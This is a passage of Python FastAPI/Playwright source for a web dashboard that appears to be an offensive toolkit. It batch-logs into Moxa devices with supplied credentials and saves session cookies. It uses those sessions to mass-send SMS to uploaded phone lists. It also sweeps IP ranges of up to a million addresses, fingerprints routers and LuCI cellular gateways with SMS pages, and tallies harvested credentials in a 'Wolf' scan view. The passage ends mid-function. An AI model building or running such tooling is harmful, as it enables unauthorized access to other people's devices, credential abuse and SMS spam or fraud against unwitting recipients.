        html += '<a href="/download-wolf/' + current + '?vendor=' + encodeURIComponent(v.id) + '" class="download-link" style="margin:4px;background:rgba(236,72,153,.2);border-color:#ec4899;font-size:13px;padding:8px 14px">' + esc(v.name) + ' (' + v.count + ') 📥</a>';
      });
      document.getElementById('wolfVendorList').innerHTML = html;
      document.getElementById('wolfVendorSection').style.display = 'block';
      document.getElementById('wolfDownloadAllLink').href = '/download-wolf/' + current;
    }catch(e){}
  }
  async function poll(){
    if(!current) return;
    try{
      var r = await fetch('/status-wolf-scan/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var pct = d.total ? Math.round(d.done/d.total*100) : 0;
      document.getElementById('wolfScanProgressBar').style.width = pct + '%';
      var etaTxt = '';
      if(d.eta_seconds && d.rate_per_sec && d.status === 'running'){
        var em = Math.floor(d.eta_seconds / 60);
        var es = d.eta_seconds % 60;
        etaTxt = ' | ' + d.rate_per_sec + '/s | ETA: ' + em + 'm ' + es + 's';
      }
      document.getElementById('wolfScanProgress').textContent = d.done + '/' + d.total + ' (' + pct + '%) - ' + d.status + etaTxt;
      document.getElementById('wolfFoundBadge').textContent = '🐺 Found: ' + (d.found_count || 0);
      document.getElementById('wolfCredsBadge').textContent = '🔑 Creds: ' + (d.creds_count || 0);
      var credsDl = document.getElementById('wolfDownloadCredsLink');
      if(credsDl){
        if((d.creds_count || 0) > 0){
          credsDl.style.display = 'inline-block';
          credsDl.href = '/download-wolf-creds/' + current;
        } else {
          credsDl.style.display = 'none';
        }
      }
      document.getElementById('wolfDoneBadge').textContent = '✅ Done: ' + d.done;
      var html = '';
      (d.results || []).slice().reverse().forEach(function(x, i){
        var probeB = (x.probe && x.probe !== 'none') ? '<span class="badge badge-success">📱 '+esc(x.probe)+'</span>' : '<span class="badge badge-normal">-</span>';
        var credsB = '<span class="badge badge-normal">-</span>';
        if(x.creds && x.creds.success){
          credsB = '<span class="badge badge-success">🔑 '+esc(x.creds.success)+'</span>';
        } else if(x.creds && x.creds.note){
          credsB = '<span class="badge badge-normal" title="'+esc(x.creds.note)+'">-</span>';
        }
        var sc = x.score >= 150 ? '#2ecc71' : x.score >= 100 ? '#f39c12' : '#3498db';
        html += '<tr><td>'+(i+1)+'</td><td dir="ltr">'+esc(x.ip)+':'+x.port+'</td><td dir="ltr">'+esc(x.vendor||'-')+'</td><td dir="ltr" style="color:'+sc+';font-weight:bold">'+x.score+'</td><td>'+probeB+'</td><td>'+credsB+'</td><td dir="ltr" style="font-size:11px">'+esc((x.title||'-').substring(0,40))+'</td></tr>';
      });
      document.querySelector('#wolfScanTable tbody').innerHTML = html;
      stopBtn.style.display = (d.status === 'running') ? 'block' : 'none';
      if((d.found_count || 0) > 0) updateVendors();
      if(d.status === 'completed' || d.status === 'stopped' || d.status === 'error'){
        clearInterval(timer); btn.disabled = false; btn.textContent = '🚀 Start Scan'; stopBtn.style.display = 'none';
        updateVendors();
      }
    }catch(e){ console.error(e); }
  }
  (async function(){
    try{
      var jr = await fetch('/wolf-scan-jobs'); var jd = await jr.json();
      var jobs = jd.jobs || [];
      var saved = localStorage.getItem('wolfScanJob');
      var active = jobs.find(function(j){ return j.status === 'running'; });
      if(active) saved = active.job_id;
      else if(!saved || !jobs.some(function(j){ return j.job_id === saved; })) saved = jobs.length ? jobs[0].job_id : null;
      if(saved){
        current = saved; localStorage.setItem('wolfScanJob', saved);
        rc.style.display = 'block'; poll(); timer = setInterval(poll, 2000);
      }
    }catch(e){}
  })();
}catch(e){ console.error('WolfScan:', e); }
})();
</script>
</body></html>'''

@app.get("/", response_class=HTMLResponse)
async def index(): return INDEX_HTML

@app.get("/health")
async def health(): return {"status": "ok"}

# ===== MOXA LOGIN =====
@app.post("/start-moxa")
async def start_moxa(file: UploadFile = File(...), user: str = Form(...), password: str = Form(...)):
    raw = await file.read()
    targets = [ln.strip() for ln in raw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not targets: raise HTTPException(400, "Empty file")
    jid = str(uuid.uuid4())[:8]
    MOXA_JOBS[jid] = {"status":"running","total":len(targets),"done":0,"results":[],"success_count":0,"created_at":datetime.utcnow().isoformat(),"user":user}
    _save_moxa()
    asyncio.create_task(_run_moxa(jid, targets, user, password))
    return {"job_id": jid, "total": len(targets)}

@app.get("/status-moxa/{jid}")
async def status_moxa(jid: str):
    if jid not in MOXA_JOBS: raise HTTPException(404)
    return MOXA_JOBS[jid]

@app.get("/download-moxa-txt/{jid}")
async def download_moxa_txt(jid: str):
    job = MOXA_JOBS.get(jid)
    if not job: raise HTTPException(404)
    targets = []
    for r in job.get("results", []):
        if str(r.get("status","")).lower() == "success":
            t = str(r.get("target","")).strip()
            if t and "://" not in t and ":" not in t: t += ":80"
            if t: targets.append(t)
    content = "\n".join(targets) + ("\n" if targets else "")
    return StreamingResponse(iter([content]), media_type="text/plain; charset=utf-8",
        headers={"Content-Disposition": f'attachment; filename="moxa_success_{jid}.txt"'})

async def _run_moxa(jid, targets, user, password):
    job = MOXA_JOBS[jid]
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            try:
                for t in targets:
                    res = await _moxa_login_one(browser, t, user, password)
                    job["results"].append(res); job["done"] += 1
                    job["success_count"] = sum(1 for r in job["results"] if r.get("status") == "success")
                    _save_moxa()
            finally: await browser.close()
        job["status"] = "completed"
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    _save_moxa()

async def _moxa_login_one(browser, target, user, pw, timeout=15000):
    res = {"target": target, "status": "failed", "reason": "", "cookies": ""}
    scheme = "http"; host = target
    if target.startswith("https://"): scheme = "https"; host = target.replace("https://","").split("/")[0]
    elif target.startswith("http://"): host = target.replace("http://","").split("/")[0]
    base = f"{scheme}://{host}"
    ctx = None
    try:
        ctx = await browser.new_context(ignore_https_errors=True)
        page = await ctx.new_page()
        await page.goto(f"{base}/Login.asp", wait_until="networkidle", timeout=timeout)
        await page.fill('input[name="Username"]', user)
        await page.fill('input[name="Password"]', pw)
        await page.click('input[name="Submit"]')
        await page.wait_for_load_state("networkidle", timeout=timeout)
        await page.goto(f"{base}/home.asp", wait_until="networkidle", timeout=timeout)
        if "toplogo" in (await page.content()) and "InputPassword" not in (await page.content()):
            res["status"] = "success"; res["reason"] = "Login OK"
            res["cookies"] = json.dumps(await ctx.cookies())
        else: res["reason"] = "Wrong creds"
    except Exception as e: res["reason"] = str(e)[:100]
    finally:
        if ctx:
            try: await ctx.close()
            except Exception: pass
    return res

# ===== MOXA SMS =====
@app.post("/start-moxa-sms")
async def start_moxa_sms(targets: UploadFile = File(...), phones: UploadFile = File(...), msg_file: UploadFile = File(None), msg_text: str = Form(""), user: str = Form(...), password: str = Form(...), delay: int = Form(10)):
    t_list = [ln.strip() for ln in (await targets.read()).decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    p_list = [ln.strip() for ln in (await phones.read()).decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    messages = []
    if msg_file and msg_file.filename:
        messages = [ln.strip() for ln in (await msg_file.read()).decode("utf-8","ignore").splitlines() if ln.strip()]
    if not messages and msg_text.strip(): messages = [msg_text.strip()]
    if not t_list or not p_list or not messages: raise HTTPException(400, "Missing data")
    tasks = []
    for t in t_list:
        for ph in p_list:
            tasks.append((t, ph, messages[len(tasks) % len(messages)]))
    jid = str(uuid.uuid4())[:8]
    MOXA_SMS_JOBS[jid] = {"status":"running","total":len(tasks),"done":0,"results":[],"success_count":0,"created_at":datetime.utcnow().isoformat(),"user":user}
    _save_moxa_sms()
    asyncio.create_task(_run_moxa_sms(jid, tasks, user, password, delay))
    return {"job_id": jid, "total": len(tasks)}

@app.get("/status-moxa-sms/{jid}")
async def status_moxa_sms(jid: str):
    if jid not in MOXA_SMS_JOBS: raise HTTPException(404)
    return MOXA_SMS_JOBS[jid]

@app.post("/stop-moxa-sms/{jid}")
async def stop_moxa_sms(jid: str):
    if jid not in MOXA_SMS_JOBS: raise HTTPException(404)
    job = MOXA_SMS_JOBS[jid]
    if job.get("status") in ("completed","error"): return {"ok": False}
    job["status"] = "stopped"; _save_moxa_sms()
    return {"ok": True, "done": job.get("done",0)}

async def _run_moxa_sms(jid, tasks, user, password, delay):
    job = MOXA_SMS_JOBS[jid]
    stopped = False
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            try:
                for target, phone, msg in tasks:
                    if job.get("status") == "stopped": stopped = True; break
                    res = await _moxa_send_one(browser, target, user, password, phone, msg)
                    job["results"].append(res); job["done"] += 1
                    job["success_count"] = sum(1 for r in job["results"] if r.get("status") == "success")
                    _save_moxa_sms()
                    for _ in range(max(1, int(delay))):
                        if job.get("status") == "stopped": stopped = True; break
                        await asyncio.sleep(1)
                    if stopped: break
            finally: await browser.close()
        job["status"] = "stopped" if stopped else "completed"
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    _save_moxa_sms()

async def _moxa_send_one(browser, target, user, pw, phone, msg, timeout=20000):
    res = {"target": target, "phone": phone, "status": "failed", "reason": ""}
    scheme = "http"; host = target
    if target.startswith("https://"): scheme = "https"; host = target.replace("https://","").split("/")[0]
    elif target.startswith("http://"): host = target.replace("http://","").split("/")[0]
    base = f"{scheme}://{host}"
    ctx = None
    try:
        ctx = await browser.new_context(ignore_https_errors=True)
        page = await ctx.new_page()
        await page.goto(f"{base}/Login.asp", wait_until="domcontentloaded", timeout=timeout)
        await page.fill('input[name="Username"]', user)
        await page.fill('input[name="Password"]', pw)
        await page.click('input[name="Submit"]')
        await page.wait_for_load_state("networkidle", timeout=timeout)
        await page.goto(f"{base}/manualSMS.asp", wait_until="domcontentloaded", timeout=timeout)
        await page.wait_for_timeout(1000)
        if "Login.asp" in page.url or "InputPassword" in (await page.content()):
            res["reason"] = "Session failed"; return res
        filled = False
        for sel in ['input[name="PhoneNumber"]','input[name="PhoneNo"]','input[name="Phone"]','input[name*="phone" i]','input[type="text"]']:
            el = await page.query_selector(sel)
            if el and await el.is_visible():
                await el.click(); await page.keyboard.type(phone, delay=100); filled = True; break
        if not filled: res["reason"] = "Phone field not found"; return res
        filled = False
        for sel in ['textarea[name="Message"]','textarea[name="Content"]','textarea[name="SMSContent"]','textarea','input[name="Message"]']:
            el = await page.query_selector(sel)
            if el and await el.is_visible():
                await el.click(); await page.keyboard.type(msg, delay=50); filled = True; break
        if not filled: res["reason"] = "Message field not found"; return res
        clicked = False
        for sel in ['input[name="Submit"]','input[type="submit"]','button:has-text("Send")','input[value*="Send" i]']:
            el = await page.query_selector(sel)
            if el and await el.is_visible(): await el.click(); clicked = True; break
        if not clicked: res["reason"] = "Send button not found"; return res
        await page.wait_for_load_state("networkidle", timeout=timeout)
        await page.wait_for_timeout(2000)
        nc = await page.content()
        if "success" in nc.lower() or "sent" in nc.lower() or "manualSMS.asp" in page.url:
            res["status"] = "success"; res["reason"] = "SMS Sent"
        else: res["reason"] = "Unknown response"
    except Exception as e: res["reason"] = str(e)[:100]
    finally:
        if ctx:
            try: await ctx.close()
            except Exception: pass
    return res

# ===== INSPECT =====
@app.get("/inspect", response_class=HTMLResponse)
async def inspect(url: str = ""):
    url = url.strip()
    if not url.startswith(("http://","https://")): url = "https://" + url
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            try:
                ctx = await browser.new_context(ignore_https_errors=True)
                page = await ctx.new_page()
                response = await page.goto(url, wait_until="domcontentloaded", timeout=45000)
                await page.wait_for_timeout(2000)
                title = await page.title()
                server = ""
                if response:
                    for k, v in (response.headers or {}).items():
                        if k.lower() == "server": server = str(v)[:100]; break
                shot = await page.screenshot()
                return f"<!DOCTYPE html><html dir='rtl'><head><meta charset='utf-8'><style>body{{font-family:system-ui;background:#0f172a;color:#e2e8f0;padding:24px}}img{{max-width:100%;border-radius:8px}}a{{color:#38bdf8}}</style></head><body><h1>Inspect</h1><p><b>URL:</b> {url}</p><p><b>Title:</b> {title}</p><p><b>Server:</b> {server or '-'}</p><img src='data:image/png;base64,{base64.b64encode(shot).decode()}'><p><a href='/'>← Back</a></p></body></html>"
            finally: await browser.close()
    except Exception as e:
        return f"<html><body style='background:#0f172a;color:#f87171;padding:40px'><h1>Error</h1><pre>{str(e)[:500]}</pre><p><a href='/' style='color:#38bdf8'>← Back</a></p></body></html>"

# ===== IP RANGE =====
def _ip_to_int(ip):
    parts = ip.strip().split(".")
    if len(parts) != 4: raise ValueError("Invalid IPv4")
    nums = [int(p) for p in parts]
    if any(n < 0 or n > 255 for n in nums): raise ValueError("range")
    return (nums[0]<<24) | (nums[1]<<16) | (nums[2]<<8) | nums[3]

def _int_to_ip(n): return f"{(n>>24)&0xFF}.{(n>>16)&0xFF}.{(n>>8)&0xFF}.{n&0xFF}"

def _quick_port_check(ip, port, timeout=2):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        result = sock.connect_ex((ip, port))
        sock.close()
        return result == 0
    except Exception: return False

async def _scan_one_range(browser, jid, ip, port, timeout=10000):
    res = {"ip": ip, "port": port, "server": "", "title": "", "http_status": 0, "status": "failed", "reason": "", "has_screenshot": False}
    alive = await asyncio.to_thread(_quick_port_check, ip, port, 2)
    if not alive: res["reason"] = "port closed"; return res
    ctx = None
    try:
        ctx = await browser.new_context(ignore_https_errors=True, viewport={"width":1280,"height":720})
        page = await ctx.new_page()
        url = f"https://{ip}:{port}" if port == 443 else f"http://{ip}:{port}"
        response = None
        try: response = await page.goto(url, wait_until="domcontentloaded", timeout=timeout)
        except Exception as e: res["reason"] = str(e)[:80]; return res
        if response:
            res["http_status"] = response.status
            for k, v in (response.headers or {}).items():
                if k.lower() == "server": res["server"] = str(v)[:100]; break
        try: res["title"] = (await page.title() or "")[:120]
        except Exception: pass
        try:
            shot_dir = os.path.join(SHOT_DIR, "range_"+jid)
            os.makedirs(shot_dir, exist_ok=True)
            await page.screenshot(path=os.path.join(shot_dir, f"{ip.replace('.','_')}_{port}.png"))
            res["has_screenshot"] = True
        except Exception: pass
        res["status"] = "ok"
    except Exception as e: res["reason"] = str(e)[:100]
    finally:
        if ctx:
            try: await ctx.close()
            except Exception: pass
    return res

@app.post("/start-range")
async def start_range(start_ip: str = Form(...), end_ip: str = Form(""), port: int = Form(80), batch_size: int = Form(100), concurrency: int = Form(3)):
    try:
        start = _ip_to_int(start_ip)
        end = _ip_to_int(end_ip) if end_ip.strip() else start + 1000000
    except Exception as e: raise HTTPException(400, f"Invalid IP: {e}")
    if end < start: raise HTTPException(400, "end < start")
    jid = str(uuid.uuid4())[:8]
    RANGE_JOBS[jid] = {"status":"pending","start_ip":start_ip,"end_ip":end_ip or "(auto)","port":port,"batch_size":batch_size,"concurrency":concurrency,"start_int":start,"end_int":end,"next_int":start,"last_ip":None,"processed":0,"batch_number":0,"results":[],"created_at":datetime.utcnow().isoformat()}
    _save_range()
    asyncio.create_task(_process_range_batch(jid))
    return {"job_id": jid}

@app.post("/continue-range/{jid}")
async def continue_range(jid: str):
    if jid not in RANGE_JOBS: raise HTTPException(404)
    job = RANGE_JOBS[jid]
    if job["next_int"] > job["end_int"]: raise HTTPException(400, "Complete")
    job["status"] = "pending"; _save_range()
    asyncio.create_task(_process_range_batch(jid))
    return {"ok": True}

@app.get("/status-range/{jid}")
async def status_range(jid: str):
    if jid not in RANGE_JOBS: raise HTTPException(404)
    return RANGE_JOBS[jid]

@app.get("/range-screenshot/{jid}/{ip}/{port}")
async def range_screenshot(jid: str, ip: str, port: int):
    path = os.path.join(SHOT_DIR, "range_"+jid, f"{ip.replace('.','_')}_{port}.png")
    if not os.path.exists(path): raise HTTPException(404)
    return FileResponse(path, media_type="image/png")

@app.get("/download-range/{jid}")
async def download_range(jid: str):
    job = RANGE_JOBS.get(jid)
    if not job: raise HTTPException(404)
    buf = io.StringIO(); w = csv.writer(buf)
    w.writerow(["IP","Port","Server","Title","HTTP_Status","Status","Reason"])
    for r in job["results"]:
        w.writerow([r.get("ip",""), r.get("port",""), r.get("server",""), r.get("title",""), r.get("http_status",""), r.get("status",""), r.get("reason","")])
    buf.seek(0)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv",
        headers={"Content-Disposition": f'attachment; filename="range_{jid}.csv"'})

async def _process_range_batch(jid):
    job = RANGE_JOBS[jid]
    job["status"] = "processing"
    job["batch_number"] = job.get("batch_number", 0) + 1
    batch_start = job["next_int"]
    batch_end = min(batch_start + job["batch_size"] - 1, job["end_int"])
    _save_range()
    sem = asyncio.Semaphore(job.get("concurrency", 3))
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
        async def one(i):
            async with sem:
                ip = _int_to_ip(i)
                try: res = await _scan_one_range(browser, jid, ip, job["port"])
                except Exception as e: res = {"ip":ip,"port":job["port"],"server":"","title":"","http_status":0,"status":"failed","reason":str(e)[:80],"has_screenshot":False}
                job["results"].append(res); job["processed"] += 1
                job["last_ip"] = ip; job["next_int"] = i + 1
                _save_range()
        try: await asyncio.gather(*[one(i) for i in range(batch_start, batch_end+1)])
        finally: await browser.close()
    job["status"] = "completed" if job["next_int"] > job["end_int"] else "paused"
    _save_range()

# ===== AUTO ROUTER SCANNER =====
@app.post("/scan-all-urls")
async def scan_all_urls(file: UploadFile = File(...), timeout: int = Form(10000), concurrency: int = Form(3)):
    raw = await file.read()
    urls = [ln.strip() for ln in raw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not urls: raise HTTPException(400, "Empty file")
    cleaned = []
    for u in urls:
        if not u.startswith(("http://","https://")): u = "http://" + u
        cleaned.append(u)
    jid = str(uuid.uuid4())[:8]
    ROUTER_JOBS[jid] = {"status":"running","total":len(cleaned),"done":0,"router_count":0,"routers":[],"results":[],"timeout":max(3000,min(timeout,60000)),"concurrency":max(1,min(concurrency,5)),"started_at":datetime.utcnow().isoformat()}
    _save_router()
    asyncio.create_task(_run_scan_all(jid, cleaned))
    return {"job_id": jid, "total": len(cleaned)}

@app.get("/status-scan-all/{jid}")
async def status_scan_all(jid: str):
    if jid not in ROUTER_JOBS: raise HTTPException(404)
    job = ROUTER_JOBS[jid]
    return {"status":job["status"],"total":job["total"],"done":job["done"],"router_count":job["router_count"],"routers":job["routers"],"results":job["results"][-100:]}

@app.post("/stop-scan-all/{jid}")
async def stop_scan_all(jid: str):
    if jid not in ROUTER_JOBS: raise HTTPException(404)
    job = ROUTER_JOBS[jid]
    if job["status"] in ("completed","error"): return {"ok": False}
    job["status"] = "stopped"; _save_router()
    return {"ok": True, "done": job["done"], "router_count": job["router_count"]}

@app.get("/download-routers/{jid}")
async def download_routers(jid: str):
    if jid not in ROUTER_JOBS: raise HTTPException(404)
    job = ROUTER_JOBS[jid]
    routers = job.get("routers", [])
    if not routers: raise HTTPException(400, "No routers found")
    content = "\n".join(routers) + "\n"
    return StreamingResponse(iter([content]), media_type="text/plain; charset=utf-8",
        headers={"Content-Disposition": f'attachment; filename="routers_{jid}.txt"'})

async def _run_scan_all(jid, urls):
    job = ROUTER_JOBS[jid]
    timeout = job["timeout"]
    sem = asyncio.Semaphore(job["concurrency"])
    try:
        async with async_playwright() as p:
            try:
                browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage","--disable-gpu"])
            except Exception as e:
                job["status"] = "error"; job["error"] = f"launch: {str(e)[:150]}"; _save_router(); return
            try:
                async def one(idx, url):
                    async with sem:
                        if job["status"] == "stopped": return
                        try:
                            res = await _scan_one_url_auto(browser, idx, url, timeout)
                        except Exception as e:
                            res = {"index":idx,"url":url,"server":"","title":"","http_status":0,"status":"failed","reason":str(e)[:120],"is_router":False,"score":0,"matched_keywords":[]}
                        job["results"].append(res); job["done"] += 1
                        if res.get("is_router"):
                            job["router_count"] += 1; job["routers"].append(url)
                        _save_router()
                batch_size = 20
                for i in range(0, len(urls), batch_size):
                    if job["status"] == "stopped": break
                    batch = urls[i:i+batch_size]
                    await asyncio.gather(*[one(i+j, u) for j, u in enumerate(batch)])
            finally: await browser.close()
        job["status"] = "stopped" if job["status"] == "stopped" else "completed"
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    _save_router()

async def _scan_one_url_auto(browser, idx, url, timeout):
    res = {"index":idx,"url":url,"server":"","title":"","http_status":0,"status":"failed","reason":"","is_router":False,"score":0,"matched_keywords":[]}
    ctx = None
    try:
        ctx = await browser.new_context(ignore_https_errors=True, viewport={"width":1280,"height":720})
        page = await ctx.new_page()
        response = None
        try: response = await page.goto(url, wait_until="domcontentloaded", timeout=timeout)
        except Exception as e: res["reason"] = str(e)[:120]; return res
        if response:
            res["http_status"] = response.status
            for k, v in (response.headers or {}).items():
                if k.lower() == "server": res["server"] = str(v)[:100]; break
        try:
            tv = await page.title() or ""
            res["title"] = tv[:200]
        except Exception: tv = ""
        try:
            bt = await page.evaluate("() => document.body ? document.body.innerText : ''")
        except Exception: bt = ""
        combined = (tv + " " + (bt or "")).lower()
        score = 0; matched = []
        for kw, weight in ROUTER_KEYWORDS.items():
            if kw in combined: score += weight; matched.append(kw)
        res["is_router"] = score >= ROUTER_THRESHOLD
        res["score"] = score
        res["matched_keywords"] = matched
        res["status"] = "ok"
    except Exception as e: res["reason"] = str(e)[:120]
    finally:
        if ctx:
            try: await ctx.close()
            except Exception: pass
    return res


@app.get("/moxa-jobs")
async def moxa_jobs_list():
    items = [{"job_id":k, "status":v.get("status",""), "total":v.get("total",0),
              "done":v.get("done",0), "success_count":v.get("success_count",0),
              "created_at":v.get("created_at","")}
             for k, v in MOXA_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}

@app.get("/moxa-sms-jobs")
async def moxa_sms_jobs_list():
    items = [{"job_id":k, "status":v.get("status",""), "total":v.get("total",0),
              "done":v.get("done",0), "success_count":v.get("success_count",0),
              "created_at":v.get("created_at","")}
             for k, v in MOXA_SMS_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}

@app.get("/range-jobs")
async def range_jobs_list():
    items = [{"job_id":k, "status":v.get("status",""), "processed":v.get("processed",0),
              "start_ip":v.get("start_ip",""), "last_ip":v.get("last_ip",""),
              "created_at":v.get("created_at","")}
             for k, v in RANGE_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}

@app.get("/scan-all-jobs")
async def scan_all_jobs_list():
    items = [{"job_id":k, "status":v.get("status",""), "total":v.get("total",0),
              "done":v.get("done",0), "router_count":v.get("router_count",0),
              "created_at":v.get("started_at","")}
             for k, v in ROUTER_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}


# ===== URL SCREENSHOT =====
@app.post("/start-url-shot")
async def start_url_shot(file: UploadFile = File(...), timeout: int = Form(15000)):
    raw = await file.read()
    urls = [ln.strip() for ln in raw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not urls: raise HTTPException(400, "Empty")
    cleaned = [(u if u.startswith(("http://","https://")) else "http://"+u) for u in urls]
    jid = str(uuid.uuid4())[:8]
    URL_SHOT_JOBS[jid] = {"status":"ready","urls":cleaned,"next_index":0,"total":len(cleaned),
        "results":[],"timeout":max(5000,min(timeout,60000)),"created_at":datetime.utcnow().isoformat()}
    _save_url_shot()
    return {"job_id": jid, "total": len(cleaned)}

@app.post("/next-url-shot/{jid}")
async def next_url_shot(jid: str, count: int = 1):
    if jid not in URL_SHOT_JOBS: raise HTTPException(404)
    job = URL_SHOT_JOBS[jid]
    if job["next_index"] >= job["total"]:
        return {"done": True, "results": [], "processed": job["next_index"], "total": job["total"]}
    count = max(1, min(count, 20))
    timeout = job.get("timeout", 15000)
    start_idx = job["next_index"]
    end_idx = min(start_idx + count, job["total"])
    pairs = [(i, job["urls"][i]) for i in range(start_idx, end_idx)]
    job["status"] = "processing"; _save_url_shot()
    try:
        results = await _url_shot_batch(jid, pairs, timeout)
    except Exception as e:
        results = [{"index":i,"url":u,"server":"","title":"","http_status":0,
                    "status":"failed","reason":str(e)[:120],"has_screenshot":False} for i,u in pairs]
    job["results"].extend(results); job["next_index"] = end_idx
    job["status"] = "completed" if job["next_index"] >= job["total"] else "ready"
    _save_url_shot()
    return {"done": job["status"]=="completed", "results": results,
            "processed": job["next_index"], "total": job["total"]}

@app.get("/status-url-shot/{jid}")
async def status_url_shot(jid: str):
    if jid not in URL_SHOT_JOBS: raise HTTPException(404)
    j = URL_SHOT_JOBS[jid]
    return {"job_id":jid,"status":j["status"],"processed":j["next_index"],
            "total":j["total"],"results":j["results"][-50:]}

@app.get("/url-shot-img/{jid}/{idx}")
async def url_shot_img(jid: str, idx: int):
    path = os.path.join(SHOT_DIR, "urlshot_" + jid, f"{idx:05d}.png")
    if not os.path.exists(path): raise HTTPException(404)
    return FileResponse(path, media_type="image/png")

@app.get("/download-url-shot/{jid}")
async def download_url_shot(jid: str):
    if jid not in URL_SHOT_JOBS: raise HTTPException(404)
    urls = [r.get("url","") for r in URL_SHOT_JOBS[jid].get("results",[]) if r.get("url")]
    if not urls: raise HTTPException(400, "No URLs processed")
    content = "\n".join(urls) + "\n"
    return StreamingResponse(iter([content]), media_type="text/plain; charset=utf-8",
        headers={"Content-Disposition": f'attachment; filename="url_shot_{jid}.txt"'})

@app.get("/url-shot-jobs")
async def url_shot_jobs():
    items = [{"job_id":k,"status":v.get("status",""),"total":v.get("total",0),
              "done":v.get("next_index",0),"created_at":v.get("created_at","")}
             for k,v in URL_SHOT_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}

async def _url_shot_batch(jid, pairs, timeout):
    results = []
    sd = os.path.join(SHOT_DIR, "urlshot_" + jid)
    os.makedirs(sd, exist_ok=True)
    # حذف الصور القديمة
    try:
        for f in os.listdir(sd):
            try: os.remove(os.path.join(sd, f))
            except Exception: pass
    except Exception: pass
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage"])
            try:
                for idx, url in pairs:
                    res = {"index":idx,"url":url,"server":"","title":"","http_status":0,
                           "status":"failed","reason":"","has_screenshot":False}
                    ctx = None
                    try:
                        ctx = await browser.new_context(ignore_https_errors=True, viewport={"width":1280,"height":720})
                        page = await ctx.new_page()
                        resp = None
                        try: resp = await page.goto(url, wait_until="domcontentloaded", timeout=timeout)
                        except Exception as e: res["reason"] = str(e)[:120]
                        else:
                            if resp:
                                res["http_status"] = resp.status
                                for k,v in (resp.headers or {}).items():
                                    if k.lower() == "server": res["server"] = str(v)[:100]; break
                            try: res["title"] = (await page.title() or "")[:200]
                            except Exception: pass
                            try:
                                await page.screenshot(path=os.path.join(sd, f"{idx:05d}.png"), full_page=False)
                                res["has_screenshot"] = True
                            except Exception: pass
                            res["status"] = "ok"
                    except Exception as e: res["reason"] = str(e)[:120]
                    finally:
                        if ctx:
                            try: await ctx.close()
                            except Exception: pass
                    results.append(res)
            finally: await browser.close()
    except Exception as e:
        done_idx = set(r["index"] for r in results)
        for idx, url in pairs:
            if idx not in done_idx:
                results.append({"index":idx,"url":url,"server":"","title":"","http_status":0,
                                "status":"failed","reason":str(e)[:120],"has_screenshot":False})
    return results


# ===== LUCI SCANNER =====
LUCI_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Connection": "close",
}
LUCI_SMS_PATHS = [
    "/cgi-bin/luci/admin/services/sms",
    "/cgi-bin/luci/admin/modem/sms",
    "/cgi-bin/luci/admin/services/sms-tool",
]

def _luci_port_open(ip, port, timeout):
    try:
        with socket.create_connection((ip, port), timeout=timeout):
            return True
    except Exception:
        return False

def _luci_check_router(target, timeout):
    try:
        parts = target.rsplit(":", 1)
        if len(parts) != 2: return None
        ip, port_str = parts
        port = int(port_str)
    except Exception:
        return None
    if not _luci_port_open(ip, port, min(timeout, 2.8)):
        return None
    scheme = "https" if port == 443 else "http"
    base = f"{scheme}://{ip}:{port}"
    session = requests.Session()
    session.headers.update(LUCI_HEADERS)
    session.verify = False
    title = ""; is_target = False; has_sms = False; reasons = []
    try:
        r = session.get(f"{base}/cgi-bin/luci", timeout=timeout, allow_redirects=True)
        text = r.text
        low = text.lower()
        if "<title>" in low:
            si = low.find("<title>") + 7
            ei = low.find("</title>", si)
            if ei > si: title = text[si:ei].strip()[:55]
        if "luci_username" in low and "luci-static/bootstrap" in low:
            is_target = True; reasons.append("luci-form")
        if "cellular status" in low or ("cellular" in low and "strength" in low):
            is_target = True; reasons.append("Cellular")
        if "cell_router" in low: reasons.append("Cell_Router")
        if "cm685" in low: reasons.append("CM685")
    except Exception:
        return None
    if not is_target: return None
    for path in LUCI_SMS_PATHS:
        try:
            r = session.get(base + path, timeout=3.8, allow_redirects=True)
            t = r.text.lower()
            if f'action="{path}"' in t or f"action='{path}'" in t:
                has_sms = True; reasons.append("SMS"); break
            if "authorization required" in t and "sms" in path:
                has_sms = True; reasons.append("SMS"); break
        except Exception:
            continue
    return {"ip": ip, "port": port, "title": title, "reasons": reasons,
            "has_sms": has_sms, "line": f"{ip}:{port} | {title} | {' + '.join(reasons)}"}

def _luci_scan_sync(jid, targets, timeout, threads):
    job = LUCI_SCAN_JOBS[jid]
    CHUNK_SIZE = 500
    with ThreadPoolExecutor(max_workers=threads) as ex:
        idx = 0
        total = len(targets)
